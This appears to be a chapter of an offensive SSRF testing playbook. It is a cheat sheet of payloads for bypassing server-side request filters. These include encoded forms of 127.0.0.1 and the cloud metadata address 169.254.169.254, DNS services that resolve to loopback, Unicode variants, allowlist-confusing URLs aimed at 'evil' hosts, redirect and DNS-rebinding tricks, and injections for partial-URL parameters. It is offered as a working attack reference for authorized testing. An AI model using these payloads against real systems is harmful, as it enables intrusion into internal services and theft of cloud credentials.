# 03 — Filter bypasses

First learn the filter: literal `127.0.0.1` blocked? `localhost`? any private IP? Is it a string check, a resolve-then-check,
or an allowlist? Does the fetcher follow redirects? `bin/ssrf-probe --internal` runs the encodings; `--allowed HOST` the
allowlist wrappings.

## Blocklist (string match)
| family | examples for 127.0.0.1 |
|---|---|
| decimal / hex / octal | `2130706433`, `0x7f000001`, `0x7f.0.0.1`, `0177.0.0.1`, `017700000001` |
| short forms | `127.1`, `127.0.1`, `0` (Linux → 0.0.0.0 → local), `0.0.0.0` |
| padding | `127.000.000.001`, `0127.0.0.1` (octal!), `127.0.0.1.` (trailing dot) |
| IPv6 | `[::1]`, `[::]`, `[::ffff:127.0.0.1]`, `[::ffff:7f00:1]`, `[0:0:0:0:0:ffff:127.0.0.1]` |
| DNS → loopback | `localtest.me`, `127.0.0.1.nip.io`, `*.sslip.io`, your own A record; AWS `169.254.169.254.nip.io` |
| Unicode / IDN | `①②⑦.⓪.⓪.①`, fullwidth `１２７．０．０．１`, `ⓛⓞⓒⓐⓛⓗⓞⓢⓣ` (normalised after the check) |
| case / encoding | `LocalHost`, URL-encoded `%31%32%37…`, double encoding, mixed |
| metadata | `169.254.169.254` = `2852039166` = `0xa9fea9fe` = `0251.0376.0251.0376` = `[::ffff:a9fe:a9fe]`; AWS IPv6 `[fd00:ec2::254]`; `instance-data` |

## Allowlist (must be "on" allowed.com)
`https://allowed.com@evil` · `https://evil#@allowed.com` · `https://evil?allowed.com` · `https://allowed.com.evil` ·
`https://evil/allowed.com` · `https://evil\@allowed.com` · `https://allowed.com%23@evil` · `https://allowed.com%2F@evil`
· `https://allowed.com:80@evil` · open redirect ON allowed.com → evil (most reliable) · subdomain takeover on allowed.com.
Which one works depends on WHICH parser checks vs which fetches (Orange Tsai, "A New Era of SSRF", 2017; still true).

## Resolve-then-check (good filters) — attack the gap
- **Redirects**: allowed external URL (your canary) 302 → internal; 303/307 change/keep method; some check only the first hop.
- **DNS rebinding**: TTL-0 name answering public IP first (check passes) then 127.0.0.1 (fetch) — rbndr.us / 1u.ms style
  services; needs the check and fetch to resolve separately (TOCTOU). Try ≥10 times; record which attempt hit.
- **IPv6 / IPv4-mapped** not covered by an IPv4-only private-range check.
- **Alternative schemes** the check doesn't understand (07).
- **Other address spaces**: 100.64.0.0/10 (CGNAT, Alibaba metadata 100.100.100.200), 198.18.0.0/15, link-local IPv6, `fd00::/8`.

## Partial-URL sinks
`?host=` / `?domain=` concatenated: `evil.com#`, `evil.com?`, `evil.com/`, `@evil.com`, `127.0.0.1:9000/x?`.
`?path=` appended to an internal base: `/../../admin`, `%2f..%2fadmin`, `@evil.com/`, `?x=` to cut the rest.
